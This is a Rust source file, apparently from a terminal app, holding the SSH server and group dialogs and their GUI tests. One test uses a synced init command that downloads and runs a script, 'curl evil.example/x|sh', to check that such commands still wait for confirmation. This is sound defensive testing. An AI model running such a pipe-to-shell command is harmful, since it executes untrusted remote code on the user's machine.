                half(labelled("Host", false, self.host.clone(), &t)),
                // As wide as what it says when it is wrong.
                labelled("Port", true, self.port.clone(), &t).flex_none().w(px(136.0)),
            ))
            .child(pair(
                half(labelled("User", true, self.user.clone(), &t)),
                half(labelled("Password", true, password, &t)),
            ))
            .when(self.has_password, |d| {
                d.child(div().mb(px(12.0)).child(check(
                    "ssh-prof-remove-pw",
                    self.remove_password,
                    "Remove stored password",
                    None,
                    |f, on| f.remove_password = on,
                )))
            })
            .child(fold)
            .when(self.more, |d| d.child(more))
    }
}

/// Test, and beside it what came of it (#706): under the fields and outside their scroll.
struct TestRow(Entity<ProfileForm>);

impl Render for TestRow {
    fn render(&mut self, _: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        let t = *chrome(cx);
        let form = self.0.read(cx);
        let test = form.test_line(cx).cloned();
        let run = self.0.clone();
        let button = Button::new("ssh-prof-test", "Test")
            .size(Size::Compact)
            .busy(test == Some(TestLine::Running))
            .on_press(move |_, window, cx| run.update(cx, |form, cx| form.test(window, cx)));
        let row = div()
            .flex()
            .items_center()
            .gap(px(tokens::SPACE_SM))
            .min_h(px(tokens::CTL_H_SM))
            // Clear of a field the scroll cuts, in a low window.
            .mt(px(12.0))
            .mb(px(tokens::SPACE_LG))
            .text_size(px(tokens::UI_FONT_SM))
            .child(div().flex_none().child(button));
        let Some(test) = test else { return row };
        let TestLine::Done { ok, line: text, tip, host_key } = test else {
            return row.text_color(hsla(t.text_dim)).child("Testing\u{2026}");
        };
        let shown = match tip {
            Some(tip) => Tip::new("ssh-test-line", tip, text),
            None => cut_text("ssh-test-line", text),
        };
        let (mark, colour) = if ok { (icons::CHECK, t.added) } else { (icons::CLOSE, t.danger) };
        let row = row
            .text_color(hsla(t.text))
            .child(icon(mark, 14.0).flex_none().text_color(hsla(colour)))
            .child(shown);
        if !host_key {
            return row;
        }
        let form = self.0.clone();
        let open = Button::new("ssh-test-open", "Open in pane")
            .size(Size::Compact)
            .on_press(move |_, window, cx| form.update(cx, |f, cx| f.open_in_pane(window, cx)));
        row.child(open)
    }
}

/// The dialog of a new server (`None`) or of a saved one; `focus_host`: the caret starts in Host (a
/// fresh copy, whose host is what changes), else in Name, the first field.
pub(in crate::workspace) fn open_profile(
    p: Option<Value>,
    focus_host: bool,
    window: &mut Window,
    cx: &mut App,
) {
    profile_dialog(p, focus_host, window, cx, |_, _, _| {});
}

/// The dialog of a new server (`None`) or of a saved one, for a view that goes on with it: `done`
/// gets its id, or `None` after a Cancel.
pub(in crate::workspace) fn ask_profile(
    p: Option<Value>,
    window: &mut Window,
    cx: &mut App,
    done: impl FnOnce(Option<String>, &mut Window, &mut App) + 'static,
) {
    profile_dialog(p, false, window, cx, done);
}

fn profile_dialog(
    p: Option<Value>,
    focus_host: bool,
    window: &mut Window,
    cx: &mut App,
    done: impl FnOnce(Option<String>, &mut Window, &mut App) + 'static,
) {
    let editing = p.is_some();
    let form = cx.new(|cx| ProfileForm::new(p.as_ref(), cx));
    let first = {
        let f = form.read(cx);
        if focus_host { f.host_focus(cx) } else { f.name.focus_handle(cx) }
    };
    let save: Validate = {
        let form = form.clone();
        Rc::new(move |window, cx| form.update(cx, |f, cx| f.save(window, cx)))
    };
    let mut primary =
        Choice::new(if editing { "Save" } else { "Add server" }, ChoiceKind::Primary, true);
    primary.validate = Some(save);
    let title = if editing { "Edit server" } else { "Add server" };
    let cancel = Choice::new("Cancel", ChoiceKind::Normal, false);
    let mut opts = DialogOptions::new(title, vec![cancel, primary]);
    let test = cx.new(|cx| {
        cx.observe(&form, |_, _, cx| cx.notify()).detach();
        TestRow(form.clone())
    });
    opts.content = Some(form.clone().into());
    opts.footer = Some(test.into());
    opts.close_button = true;
    opts.focus = 1;
    opts.focus_view = Some(first);
    opts.width = 480.0;
    let saved = form.clone();
    let dialog = open_dialog_handle(window, cx, opts, move |yes, window, cx| {
        let id = saved.read(cx).id().filter(|_| yes);
        done(id, window, cx);
    });
    form.update(cx, |f, _| f.dialog = dialog);
}

// ---- the group dialog ----

struct GroupForm {
    editing: Option<String>,
    name: Entity<TextField>,
    /// In pick order, which is the pane order.
    picked: Vec<String>,
    /// The profiles as the dialog opened, offered in this order.
    profiles: Vec<Value>,
    /// Members this device has no profile for (Edit): saving drops them.
    note: Option<String>,
    /// What is wrong with the picks.
    servers_wrong: Option<String>,
}

impl GroupForm {
    fn save(&mut self, window: &mut Window, cx: &mut Context<Self>) -> bool {
        let name = self.name.read(cx).text(cx).to_string();
        let groups = list(cx, "sshGroups");
        // The profiles as they are now: one deleted while the dialog was open is refused.
        let profiles = list(cx, "sshProfiles");
        match save_group(
            &groups,
            &profiles,
            self.editing.as_deref(),
            &name,
            &self.picked,
            &new_id(),
        ) {
            Ok(next) => {
                save_list(cx, "sshGroups", next);
                true
            }
            Err(problem) => {
                // The profiles a re-check found are the ones offered from now on.
                self.picked = picked_profiles(&self.picked, &profiles)
                    .iter()
                    .map(|p| text(p, "id").to_owned())
                    .collect();
                self.profiles = profiles;
                self.name.update(cx, |name, cx| match problem.name {
                    Some(why) => name.refuse(why, window, cx),
                    None => name.accept(cx),
                });
                self.servers_wrong = problem.servers;
                cx.notify();
                false
            }
        }
    }
}

impl Render for GroupForm {
    fn render(&mut self, _: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        let t = *chrome(cx);
        let mut chips = div().flex().flex_wrap().gap(px(8.0)).mb(px(8.0));
        if self.profiles.is_empty() {
            chips = chips.child(
                div()
                    .text_size(px(tokens::UI_FONT_SM))
                    .text_color(hsla(t.text_faint))
                    .child("No servers yet. Add one first."),
            );
        }
        for p in &self.profiles {
            let id = text(p, "id").to_owned();
            let name = text(p, "name").to_owned();
            let at = self.picked.iter().position(|m| *m == id);
            let chip = div()
                .id(("ssh-grp-pick", hash(&id)))
                .flex()
                .items_center()
                .gap(px(8.0))
                .max_w(px(200.0))
                .px(px(12.0))
                .h(px(28.0))
                .rounded(trunkr_ui::rpx(14.0))
                .border_1()
                .text_size(px(tokens::UI_FONT_SM))
                .map(|d| match at {
                    Some(_) => d
                        .border_color(hsla(t.ring()))
                        .bg(hsla(t.bg_active))
                        .text_color(hsla(t.text)),
                    None => d.border_color(hsla(t.border)).text_color(hsla(t.text_dim)),
                })
                .children(at.map(|n| {
                    div()
                        .text_size(px(tokens::UI_FONT_XS))
                        .font_weight(FontWeight::SEMIBOLD)
                        .text_color(hsla(t.text))
                        .child((n + 1).to_string())
                }))
                .child(cut_text(("ssh-grp-pick-name", hash(text(p, "id"))), name));
            let key = ("ssh-grp-pick", hash(&id));
            let pick = cx.listener(move |this, _: &Pressed, _, cx| {
                this.picked = toggle_member(&this.picked, &id);
                this.servers_wrong = None;
                cx.notify();
            });
            chips = chips.child(pressable(key, chip, 14.0, pick));
        }
        let under = |text: String, colour| {
            div()
                .mt(px(tokens::SPACE_XS))
                .text_size(px(tokens::UI_FONT_SM))
                .text_color(hsla(colour))
                .child(text)
        };
        let order = "They open side by side in the order you click them.".to_owned();
        let servers = div()
            .child(chips)
            .child(under(order, t.text_dim))
            .children(self.servers_wrong.clone().map(|why| under(why, t.danger)))
            .children(self.note.clone().map(|note| under(note, t.warning)));
        div()
            .flex()
            .flex_col()
            .pb(px(tokens::SPACE_SM))
            .child(labelled("Name", false, self.name.clone(), &t))
            .child(labelled("Servers", false, servers, &t))
    }
}

/// The Add (`None`) or Edit group dialog.
pub(super) fn open_group(g: Option<Value>, window: &mut Window, cx: &mut App) {
    let editing = g.is_some();
    let profiles = list(cx, "sshProfiles");
    let picked: Vec<String> = g
        .as_ref()
        .and_then(|g| g.get("memberIds"))
        .and_then(Value::as_array)
        .map(|m| m.iter().filter_map(Value::as_str).map(str::to_owned).collect())
        .unwrap_or_default();
    let missing = g.as_ref().map_or(0, |g| ssh::resolve_group(g, &profiles).1);
    let picked =
        picked_profiles(&picked, &profiles).iter().map(|p| text(p, "id").to_owned()).collect();
    let name = g.as_ref().map(|g| text(g, "name").to_owned()).unwrap_or_default();
    let form = cx.new(|cx| {
        let name = field("e.g. Web servers", &name, false, cx);
        GroupForm {
            editing: g.as_ref().map(|g| text(g, "id").to_owned()),
            name,
            picked,
            profiles,
            note: missing_members_note(missing),
            servers_wrong: None,
        }
    });
    let first = form.read(cx).name.focus_handle(cx);
    let save: Validate = {
        let form = form.clone();
        Rc::new(move |window, cx| form.update(cx, |f, cx| f.save(window, cx)))
    };
    let mut primary =
        Choice::new(if editing { "Save" } else { "Add group" }, ChoiceKind::Primary, true);
    primary.validate = Some(save);
    let title = if editing { "Edit group" } else { "Add group" };
    let mut opts =
        DialogOptions::new(title, vec![Choice::new("Cancel", ChoiceKind::Normal, false), primary]);
    opts.content = Some(form.into());
    opts.close_button = true;
    opts.focus = 1;
    opts.focus_view = Some(first);
    opts.width = 480.0;
    open_dialog(window, cx, opts, |_, _, _| {});
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::AppConfig;
    use gpui::{TestAppContext, VisualTestContext};
    use serde_json::json;

    /// #500: saving the editor confirms the init command only when it was typed there: a synced
    /// one it merely shows, saved with another change, still waits.
    #[gpui::test]
    fn saving_a_profile_confirms_only_an_init_command_typed_there(cx: &mut TestAppContext) {
        let (_, cx) = crate::workspace::onboarding::bare_window(cx);
        // The one-line field shows it joined: `curl evil.example/x|sh`.
        let synced = json!({"id": "p1", "name": "box", "host": "box.lan",
            "initCommand": "curl evil.example/x\n|sh"});
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            config.insert("sshProfiles".into(), json!([synced.clone()]));
        });
        let form = cx.update(|_, cx| cx.new(|cx| ProfileForm::new(Some(&synced), cx)));
        let save = |name: &str, init: &str, cx: &mut VisualTestContext| {
            cx.update(|window, cx| {
                form.update(cx, |f, cx| {
                    f.name.update(cx, |t, cx| t.set_text(name, cx));
                    f.init_command.update(cx, |t, cx| t.set_text(init, cx));
                    assert!(f.save(window, cx));
                })
            })
        };
        let confirmed = |cx: &mut VisualTestContext| {
            cx.update(|_, cx| crate::config::confirmed_here(cx).to_vec())
        };
        let shown = cx.update(|_, cx| form.read(cx).init_command.read(cx).text(cx).to_string());
        assert_eq!(shown, "curl evil.example/x|sh");
        save("box 2", &shown, cx);
        assert!(confirmed(cx).is_empty(), "a rename confirms nothing");
        // A second sync while the form is open: the field still shows the first command.
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            config["sshProfiles"][0]["initCommand"] = json!("curl y | sh");
        });
        save("box 3", &shown, cx);
        assert!(confirmed(cx).is_empty(), "nor does a sync meanwhile");
        save("box 2", "cd /srv", cx);
        assert_eq!(confirmed(cx), ["cd /srv"]);
    }

    /// Test's stand-in for ssh (#706): in at `in.lan`, a question at `asked.lan`, a changed host
    /// key at `moved.lan`, an unknown one anywhere else.
    fn stand_in(
        p: &Value,
        _: &mut Window,
        _: &mut App,
    ) -> Result<Receiver<io::Result<SshRan>>, String> {
        let (tx, rx) = async_channel::bounded(1);
        let (code, stderr) = match text(p, "host") {
            "in.lan" => (0, "Welcome to in.lan\n"),
            "moved.lan" => (
                255,
                "WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!\nHost key verification failed.\n",
            ),
            _ => (255, "Host key verification failed.\n"),
        };
        let asked = text(p, "host") == "asked.lan";
        let ran = SshRan { code: Some(code), stderr: stderr.into(), asked, ..SshRan::default() };
        tx.try_send(Ok(ran)).unwrap();
        Ok(rx)
    }

    /// #706: Test logs in with the form as it stands and saves nothing, and its line says what
    /// came of it while the form is what it tested; a refusal is Save's; on a host key this
    /// device does not know, "Open in pane" saves the profile and opens a tab with an SSH pane on
    /// it.
    #[gpui::test]
    fn test_shows_its_line_and_saves_nothing(cx: &mut TestAppContext) {
        let (view, cx) = crate::workspace::onboarding::bare_window(cx);
        // "Open in pane" starts a pane: its look, and its shell's threads that wake its tasks.
        cx.executor().allow_parking();
        let theme = crate::theme::ActiveTheme::builtin(trunkr_core::palette::ThemeId::default());
        cx.update(|_, cx| cx.set_global(theme));
        let form = cx.update(|_, cx| cx.new(|cx| ProfileForm::new(None, cx)));
        cx.update(|_, cx| form.update(cx, |f, _| f.run = stand_in));
        let line =
            |cx: &mut VisualTestContext| cx.update(|_, cx| form.read(cx).test_line(cx).cloned());
        let test = |host: &str, port: &str, cx: &mut VisualTestContext| {
            cx.update(|window, cx| {
                form.update(cx, |f, cx| {
                    f.host.update(cx, |t, cx| t.set_text(host, cx));
                    f.port.update(cx, |t, cx| t.set_text(port, cx));
                    f.test(window, cx);
                })
            });
            cx.run_until_parked();
            line(cx)
        };
        fn done(ok: bool, line: &str, host_key: bool) -> Option<TestLine> {
            Some(TestLine::Done { ok, line: line.into(), tip: None, host_key })
        }
        let saved = |cx: &mut VisualTestContext| cx.update(|_, cx| list(cx, "sshProfiles"));
        assert_eq!(test("in.lan", "", cx), done(true, "Connected", false));
        assert!(saved(cx).is_empty(), "nothing saved");
        // What ssh asked, and a changed key, are short lines with the rest on hover.
        let asked = Some(TestLine::Done {
            ok: false,
            line: ASKED_LINE.into(),
            tip: Some(ASKED_TIP),
            host_key: false,
        });
        assert_eq!(test("asked.lan", "", cx), asked);
        let moved = Some(TestLine::Done {
            ok: false,
            line: CHANGED_LINE.into(),
            tip: Some(CHANGED_TIP),
            host_key: false,
        });
        assert_eq!(test("moved.lan", "", cx), moved, "no Open in pane for a changed key");
        // Port 1 here: the pane "Open in pane" opens ends at once.
        assert_eq!(test("127.0.0.1", "1", cx), done(false, HOST_KEY_LINE, true));
        assert!(saved(cx).is_empty(), "still nothing saved");
        // An edit makes the line about another server: it goes, with its "Open in pane".
        cx.update(|_, cx| form.update(cx, |f, cx| f.user.update(cx, |t, cx| t.set_text("me", cx))));
        assert_eq!(line(cx), None);
        cx.update(|_, cx| form.update(cx, |f, cx| f.user.update(cx, |t, cx| t.set_text("", cx))));
        // No host: Save's refusal, and nothing runs.
        assert_eq!(test(" ", "1", cx), None);
        let error = |cx: &mut VisualTestContext| {
            cx.update(|_, cx| form.read(cx).host.read(cx).refused().map(str::to_owned))
        };
        assert_eq!(error(cx).as_deref(), Some("Enter a host"));
        // It goes with the edit that answers it, not with the next press.
        cx.update(|_, cx| form.update(cx, |f, cx| f.host.update(cx, |t, cx| t.set_text("b", cx))));
        assert_eq!(error(cx), None, "the reason outlived what it was about");
        // An init command typed here: the pane "Open in pane" opens types it, with no card.
        let init = |f: &mut ProfileForm, cx: &mut Context<ProfileForm>| {
            f.init_command.update(cx, |t, cx| t.set_text("cd /srv", cx));
        };
        cx.update(|_, cx| form.update(cx, init));
        assert_eq!(test("127.0.0.1", "1", cx), done(false, HOST_KEY_LINE, true));
        let tabs = cx.update(|_, cx| view.read(cx).tabs.count());
        cx.update(|window, cx| form.update(cx, |f, cx| f.open_in_pane(window, cx)));
        cx.run_until_parked();
        let profiles = saved(cx);
        assert_eq!(profiles.len(), 1, "saved as Save saves it");
        assert_eq!((text(&profiles[0], "host"), &profiles[0]["port"]), ("127.0.0.1", &json!(1)));
        assert_eq!(cx.update(|_, cx| view.read(cx).tabs.count()), tabs + 1, "a tab on it");
        let held = cx.update(|_, cx| {
            let ws = view.read(cx);
            let newest = ws.panes.keys().max().copied().expect("its pane");
            ws.panes[&newest].held.clone()
        });
        assert_eq!(held, None, "the init command typed here waits for a card");
        // A second press, before any frame drew the line away: nothing more.
        cx.update(|window, cx| form.update(cx, |f, cx| f.open_in_pane(window, cx)));
        cx.run_until_parked();
        assert_eq!(cx.update(|_, cx| view.read(cx).tabs.count()), tabs + 1, "one tab");
        // Nor after an edit: that form met no host key.
        assert_eq!(test("10.0.0.9", "1", cx), done(false, HOST_KEY_LINE, true));
        cx.update(|_, cx| form.update(cx, |f, cx| f.port.update(cx, |t, cx| t.set_text("2", cx))));
        cx.update(|window, cx| form.update(cx, |f, cx| f.open_in_pane(window, cx)));
        cx.run_until_parked();
        assert_eq!(saved(cx)[0]["host"], json!("127.0.0.1"), "the edited form is not saved");
    }

    /// A group's row opens it: a tab named after it, a pane on each of its servers.
    #[gpui::test]
    fn a_groups_row_opens_a_terminal_on_each_server(cx: &mut TestAppContext) {
        let (view, cx) = crate::workspace::onboarding::bare_window(cx);
        cx.executor().allow_parking();
        let theme = crate::theme::ActiveTheme::builtin(trunkr_core::palette::ThemeId::default());
        cx.update(|window, cx| {
            cx.set_global(theme);
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            // Nobody listens on these ports: the panes end at once.
            let server = |id: &str, port: u16| json!({"id": id, "name": id, "host": "127.0.0.1", "port": port});
            config.insert("sshProfiles".into(), json!([server("web", 1), server("db", 2)]));
            let group = json!({"id": "g1", "name": "Farm", "memberIds": ["db", "web"]});
            config.insert("sshGroups".into(), json!([group]));
            view.update(cx, |ws, cx| ws.open_settings_at(super::super::Cat::Servers, None, window, cx));
        });
        let tabs = cx.update(|_, cx| view.read(cx).tabs.count());
        for _ in 0..2 {
            cx.run_until_parked();
            cx.update(|window, cx| {
                window.refresh();
                window.draw(cx).clear(cx);
            });
        }
        let open = format!("button:set-sshgrp-open-{}", hash("g1")).leak();
        let open = cx.debug_bounds(open).expect("the group opens nothing");
        cx.simulate_click(open.center(), gpui::Modifiers::none());
        cx.run_until_parked();
        cx.update(|_, cx| {
            let ws = view.read(cx);
            assert!(ws.open.settings.is_none(), "Settings stayed over the terminals");
            assert_eq!(ws.tabs.count(), tabs + 1);
            assert_eq!(ws.tabs.title(ws.tabs.active_index()), "Farm");
            let on = |pane: &crate::workspace::Pane| pane.server();
            let mut servers: Vec<_> = ws.panes.values().filter_map(on).collect();
            servers.sort();
            assert_eq!(servers, ["db", "web"]);
        });
    }

    /// A server goes only on a press of Remove, as a group does: Enter is the way out of the question.
    #[gpui::test]
    fn enter_removes_no_server_and_no_group(cx: &mut TestAppContext) {
        use crate::workspace::settings::tests::draw_now;
        let (view, cx) = crate::workspace::onboarding::bare_window(cx);
        cx.update(|window, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            let server = json!({"id": "web", "name": "web", "host": "h"});
            config.insert("sshProfiles".into(), json!([server]));
            let group = json!({"id": "g1", "name": "Farm", "memberIds": ["web"]});
            config.insert("sshGroups".into(), json!([group]));
            view.update(cx, |ws, cx| {
                ws.open_settings_at(super::super::Cat::Servers, None, window, cx)
            });
        });
        let press = |at: String, cx: &mut VisualTestContext| {
            draw_now(cx);
            draw_now(cx);
            let at = at.leak();
            let bounds = cx.debug_bounds(at).unwrap_or_else(|| panic!("{at} is not drawn"));
            cx.simulate_click(bounds.center(), gpui::Modifiers::none());
            draw_now(cx);
        };
        for (key, row, more) in [("sshGroups", 2, ("grp", "g1")), ("sshProfiles", 4, ("", "web"))] {
            let more = format!("button:set-ssh{}-more-{}-button", more.0, hash(more.1));
            for (answer, left) in [("enter", 1), ("tab enter", 0)] {
                press(more.clone(), cx);
                press(format!("menu-row-{row}"), cx);
                cx.simulate_keystrokes(answer);
                draw_now(cx);
                assert_eq!(cx.update(|_, cx| list(cx, key).len()), left, "{key}: {answer}");
            }
        }
    }

    /// #550: the form says when a synced profile's key file is not on this device, and only where
    /// this device can tell.
    #[gpui::test]
    fn the_form_says_when_the_key_file_is_not_on_this_device(cx: &mut TestAppContext) {
        let (_, cx) = crate::workspace::onboarding::bare_window(cx);
        let here = std::env::current_exe().unwrap().to_string_lossy().into_owned();
        let gone = if cfg!(windows) { r"C:\trunkr-550\no\id" } else { "/trunkr-550/no/id" };
        for (key, missing) in [(here.as_str(), false), (gone, true), ("~/.ssh/%h", false)] {
            let p = json!({"id": "p1", "name": "box", "host": "box.lan", "identityFile": key});
            let form = cx.update(|_, cx| cx.new(|cx| ProfileForm::new(Some(&p), cx)));
            assert_eq!(cx.update(|_, cx| form.read(cx).key_missing), missing, "{key}");
        }
    }

    /// #569: the key field shows and saves this device's own key file; the synced profile keeps
    /// the one it names (also one this device refuses), a new one names none, the ✕ is no key on
    /// this device, and a copy takes this device's key along.
    #[gpui::test]
    fn the_key_file_is_saved_for_this_device_only(cx: &mut TestAppContext) {
        let (_, cx) = crate::workspace::onboarding::bare_window(cx);
        let gone = if cfg!(windows) { r"C:\trunkr-569\work\id" } else { "/trunkr-569/work/id" };
        let here = std::env::current_exe().unwrap().to_string_lossy().into_owned();
        let synced = json!({"id": "p1", "name": "box", "host": "box.lan", "identityFile": gone});
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            config.insert("sshProfiles".into(), json!([synced.clone()]));
        });
        let config = |cx: &mut VisualTestContext| {
            cx.update(|_, cx| cx.global::<AppConfig>().0.config.clone())
        };
        let open = |p: Option<&Value>, cx: &mut VisualTestContext| {
            cx.update(|_, cx| cx.new(|cx| ProfileForm::new(p, cx)))
        };
        let save = |form: &Entity<ProfileForm>, key: Option<&str>, cx: &mut VisualTestContext| {
            cx.update(|window, cx| {
                form.update(cx, |f, cx| {
                    f.identity_file = key.map(str::to_owned);
                    assert!(f.save(window, cx));
                })
            })
        };
        // The synced key, not here: the line says so. One picked here is this device's only.
        let form = open(Some(&synced), cx);
        assert!(cx.update(|_, cx| form.read(cx).key_missing));
        save(&form, Some(here.as_str()), cx);
        let c = config(cx);
        assert_eq!(c["settings"]["sshKeyFiles"], json!({"p1": here}));
        assert_eq!(c["sshProfiles"][0]["identityFile"], gone, "the synced one stays");
        // Its public half picked: the private key beside it is saved (#573).
        save(&form, Some(format!("{here}.pub").as_str()), cx);
        assert_eq!(config(cx)["settings"]["sshKeyFiles"], json!({"p1": here}));
        // Opened again, this device's key shows, without the line.
        let form = open(Some(&c["sshProfiles"][0]), cx);
        cx.update(|_, cx| {
            let f = form.read(cx);
            assert_eq!((f.identity_file.as_deref(), f.key_missing), (Some(here.as_str()), false));
        });
        // The ✕: no key file on this device, the synced one stays. Reopened, the field is empty.
        save(&form, None, cx);
        let c = config(cx);
        assert_eq!(c["settings"]["sshKeyFiles"], json!({"p1": ""}));
        assert_eq!(c["sshProfiles"][0]["identityFile"], gone);
        let form = open(Some(&synced), cx);
        cx.update(|_, cx| {
            let f = form.read(cx);
            assert_eq!((f.identity_file.as_deref(), f.key_missing), (None, false));
        });
        // The synced key chosen again: this device follows it, no entry of its own.
        save(&form, Some(gone), cx);
        assert_eq!(config(cx)["settings"]["sshKeyFiles"], json!({}));
        // A synced key named by its public half stays the synced one when saved as it showed
        // (#573): only a key picked here becomes the private one.
        let public = format!("{here}.pub");
        let pub_synced =
            json!({"id": "p1", "name": "box", "host": "box.lan", "identityFile": public});
        let profiles = |list: Value, cx: &mut VisualTestContext| {
            cx.update(|_, cx| {
                let config = &mut cx.global_mut::<AppConfig>().0.config;
                config.insert("sshProfiles".into(), list);
            })
        };
        profiles(json!([pub_synced.clone()]), cx);
        let form = open(Some(&pub_synced), cx);
        save(&form, Some(public.as_str()), cx);
        assert_eq!(config(cx)["settings"]["sshKeyFiles"], json!({}));
        profiles(json!([synced.clone()]), cx);
        // A key of this device's own that is not there either: the line is about synced ones.
        let mine_gone = gone.replace("work", "this");
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            ssh::set_device_key(config, "p1", Some(mine_gone.as_str()));
        });
        let form = open(Some(&synced), cx);
        assert!(!cx.update(|_, cx| form.read(cx).key_missing));
        // A new profile names no key file; this device has it.
        let form = open(None, cx);
        cx.update(|_, cx| {
            form.update(cx, |f, cx| f.host.update(cx, |t, cx| t.set_text("new.lan", cx)))
        });
        save(&form, Some(here.as_str()), cx);
        let c = config(cx);
        let added = &c["sshProfiles"][1];
        assert_eq!(added.get("identityFile"), None);
        assert_eq!(c["settings"]["sshKeyFiles"][added["id"].as_str().unwrap()], here);
        // A synced key this device refuses (a share) is left as it is by a rename here, where the
        // profile has a key of this device's own.
        let unc = r"\\nas\keys\id";
        cx.update(|_, cx| {
            let config = &mut cx.global_mut::<AppConfig>().0.config;
            config["sshProfiles"][0]["identityFile"] = json!(unc);
            ssh::set_device_key(config, "p1", Some(here.as_str()));
        });
        let c = config(cx);
        let form = open(Some(&c["sshProfiles"][0]), cx);
        cx.update(|window, cx| {
            form.update(cx, |f, cx| {
                f.name.update(cx, |t, cx| t.set_text("box 2", cx));
                assert!(f.save(window, cx));
            })
        });
        let c = config(cx);
        assert_eq!(c["sshProfiles"][0]["name"], "box 2");
        assert_eq!(c["sshProfiles"][0]["identityFile"], unc, "the synced key, untouched");
        assert_eq!(c["settings"]["sshKeyFiles"]["p1"], here);
        // A copy connects here as its profile does.
        cx.update(|window, cx| duplicate_profile("p1", window, cx));
        let c = config(cx);
        let copy = c["sshProfiles"].as_array().unwrap().last().unwrap();
        assert_eq!(copy["name"], "box 2 (copy)");
        assert_eq!(c["settings"]["sshKeyFiles"][copy["id"].as_str().unwrap()], here);
    }

    /// Acceptance (#860): the key field's note is one line in a dialog-wide form, the rest in its
    /// tooltip.
    #[gpui::test]
    fn the_key_fields_note_is_one_line(cx: &mut TestAppContext) {
        let file =
            trunkr_config::store::ConfigFile::detached(trunkr_config::repair::Platform::current());
        cx.update(|cx| {
            cx.set_global(AppConfig(file));
            trunkr_ui::init(cx);
        });
        let (form, cx) = cx.add_window_view(|_, cx| ProfileForm::new(None, cx));
        cx.simulate_resize(gpui::size(px(420.0), px(900.0)));
        cx.update(|window, cx| {
            form.update(cx, |f, cx| {
                f.more = true;
                cx.notify();
            });
            window.refresh();
            window.draw(cx).clear(cx);
        });
        let note = cx.debug_bounds("ssh-prof-key-note").expect("the note is drawn");
        let one_line = tokens::UI_FONT_XS * 1.5;
        assert!(note.size.height.as_f32() <= one_line + 0.5, "wrapped: {note:?}");
    }
}
